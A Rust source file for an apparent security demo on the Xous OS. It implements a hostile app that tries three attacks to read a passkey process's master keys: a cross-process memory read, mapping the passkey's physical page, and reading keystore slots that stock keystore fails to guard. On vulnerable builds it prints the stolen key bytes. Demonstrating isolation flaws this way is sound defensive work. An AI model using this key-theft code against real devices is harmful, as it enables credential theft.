//! Hostile detached app for the "passkey in a jail" demo (ticket 07).
//!
//! It plays a third-party app installed after the passkey and tries three ways to
//! steal the passkey process's master keys. On a Xous `board-dabao` build the MMU
//! stops attacks 1 and 2; stock keystore lets attack 3 succeed (the bug ticket 08
//! fixes). The same code on the baremetal build (ticket 09) reads the key.
//!
//! ## Fault-isolation design
//!
//! Attack 1 reads a virtual address that lives in the passkey's address space and is
//! unmapped in ours. The kernel cannot demand-page it, prints `PROGRAM HALT: CPU
//! Exception on PID n`, and terminates the WHOLE process, not just the faulting thread
//! (kernel/src/arch/riscv/irq.rs). So a thread does not isolate the fault, and a Xous
//! app cannot catch it. The ticket requires that attack 1 must not hide attacks 2 and
//! 3. We guarantee this by ordering, not isolation: attacks 2 and 3 run and log first,
//! and the faulting read runs last. Each line still starts with its own `[ATTACK n]`
//! label so the video reads 1/2/3 regardless of run order. A child process would also
//! work, but spawning a separately signed detached sub-image on Xous is far more code
//! than reordering three calls.

use passkey_demo_api::{
    LABEL_ATTACK1, LABEL_ATTACK2, LABEL_ATTACK3, OP_GET_KEY_ADDRESS, PASSKEY_APPKEY_SLOTS,
    SERVER_NAME_PASSKEY_DEMO,
};

/// Seconds to wait after boot so the passkey registers its demo server first and a
/// human has time to attach the USB serial console.
const BOOT_DELAY_MS: usize = 4000;

fn main() -> ! {
    log_server::init_wait().unwrap();
    log::set_max_level(log::LevelFilter::Info);
    log::info!("hostile-plugin PID {} up; attacking the passkey", xous::process::id());

    let tt = ticktimer::Ticktimer::new().unwrap();
    // Let the passkey boot and register its server before we look it up.
    tt.sleep_ms(BOOT_DELAY_MS).unwrap();

    let xns = xous_names::XousNames::new().unwrap();

    // Learn where the passkey's master-key buffer lives. This stands in for an attacker
    // who read the serial log; the addresses are not the secret. If the passkey (or its
    // `demo-log` feature) is not running, we skip attacks 1 and 2 and still run attack 3.
    let key_addrs = query_key_addrs(&xns, &tt);

    // Attack 2 first: it does not fault, so it is safe before the faulting read.
    match key_addrs {
        Some((_va, pa)) => attack2_map_memory(pa),
        None => log::info!("{} SKIPPED: passkey demo server not found", LABEL_ATTACK2),
    }

    // Attack 3 always runs: it only needs the keystore, which is in the main image.
    attack3_keystore(&xns);

    // Attack 1 LAST: this read faults and the kernel terminates the whole process, so
    // everything above has already reached the serial console by now.
    match key_addrs {
        Some((va, _pa)) => attack1_read_va(&tt, va),
        None => {
            log::info!("{} SKIPPED: passkey demo server not found", LABEL_ATTACK1);
            log::info!("hostile-plugin done (passkey absent); exiting");
            tt.sleep_ms(500).unwrap();
            xous::terminate_process(0)
        }
    }
}

/// Blocking scalar to the passkey demo server. Returns `(virtual, physical)` of the
/// master-key buffer, or `None` if the server is not reachable.
fn query_key_addrs(xns: &xous_names::XousNames, tt: &ticktimer::Ticktimer) -> Option<(usize, usize)> {
    // The passkey registers with connection limit None, so a plain (non-blocking)
    // lookup is right: retry a few times in case it registers slightly after us,
    // but never block forever if it is absent.
    let mut cid = None;
    for _ in 0..5 {
        match xns.request_connection(SERVER_NAME_PASSKEY_DEMO) {
            Ok(c) => {
                cid = Some(c);
                break;
            }
            Err(_) => tt.sleep_ms(500).unwrap(),
        }
    }
    let cid = cid?;

    let response =
        xous::send_message(cid, xous::Message::new_blocking_scalar(OP_GET_KEY_ADDRESS, 0, 0, 0, 0)).ok()?;
    if let xous::Result::Scalar2(va, pa) = response {
        log::info!("passkey master-key buffer: VA 0x{:08x} PA 0x{:08x}", va, pa);
        Some((va, pa))
    } else {
        log::info!("passkey demo server gave an unexpected reply: {:?}", response);
        None
    }
}

/// Attack 2: try to map the passkey's physical page into our own space. The kernel's
/// `claim_page` rejects a page owned by another PID with `MemoryInUse` (error 4,
/// kernel/src/mem.rs).
fn attack2_map_memory(pa: usize) {
    // map_memory wants a page base; the passkey may report the buffer's offset within its page
    let pa = pa & !0xFFF;
    let Some(phys) = xous::MemoryAddress::new(pa) else {
        log::info!("{} SKIPPED: passkey reported a null physical address", LABEL_ATTACK2);
        return;
    };
    match xous::map_memory(Some(phys), None, 4096, xous::MemoryFlags::R) {
        Ok(_range) => log::info!(
            "{} UNEXPECTED: mapped passkey PA 0x{:08x}; the MMU did NOT stop it",
            LABEL_ATTACK2,
            pa
        ),
        Err(e) => log::info!("{} REFUSED: map_memory(0x{:08x}) -> {:?}", LABEL_ATTACK2, pa, e),
    }
}

/// Attack 3: connect to the keystore and read every app-key slot the passkey owns.
/// Stock Dabao keystore never checks `msg.sender`, so this succeeds and prints the
/// stolen bytes; the ticket 08 fix makes it return `AccessDenied`.
fn attack3_keystore(xns: &xous_names::XousNames) {
    let ks = keystore::Keystore::new(xns);
    for &slot in PASSKEY_APPKEY_SLOTS.iter() {
        match ks.read_app_key(slot) {
            Ok(key) => log::info!("{} STOLEN slot {}: {}", LABEL_ATTACK3, slot, hex32(&key)),
            Err(xous::Error::AccessDenied) => {
                log::info!("{} REFUSED slot {}: AccessDenied", LABEL_ATTACK3, slot)
            }
            Err(e) => log::info!("{} slot {}: unexpected error {:?}", LABEL_ATTACK3, slot, e),
        }
    }
}

/// Attack 1: read the passkey's master-key virtual address. Expected to fault and halt
/// the whole process; runs last for that reason.
fn attack1_read_va(tt: &ticktimer::Ticktimer, va: usize) -> ! {
    log::info!(
        "{} reading 0x{:08x} now; if the next line is a kernel PROGRAM HALT, the MMU stopped it",
        LABEL_ATTACK1,
        va
    );
    // Give the async log server time to flush the line above to serial before we fault.
    tt.sleep_ms(500).unwrap();

    // SAFETY: intentionally invalid. `va` is a virtual address in the passkey process,
    // unmapped in our page table. The read is expected to raise a LoadPageFault that the
    // kernel cannot demand-page, so it terminates this whole process. On Xous this read
    // never returns; the `log` below only runs on a flat-memory (baremetal) build.
    let stolen = unsafe { core::ptr::read_volatile(va as *const u32) };
    log::info!(
        "{} UNEXPECTED: read 0x{:08x} from passkey VA; the MMU did NOT stop it",
        LABEL_ATTACK1,
        stolen
    );
    tt.sleep_ms(500).unwrap();
    xous::terminate_process(0)
}

/// Lowercase hex of a 32-byte key, for the serial log. Printing the stolen bytes is the
/// point of the demo.
fn hex32(bytes: &[u8; 32]) -> String {
    let mut s = String::with_capacity(64);
    for b in bytes {
        s.push_str(&format!("{:02x}", b));
    }
    s
}
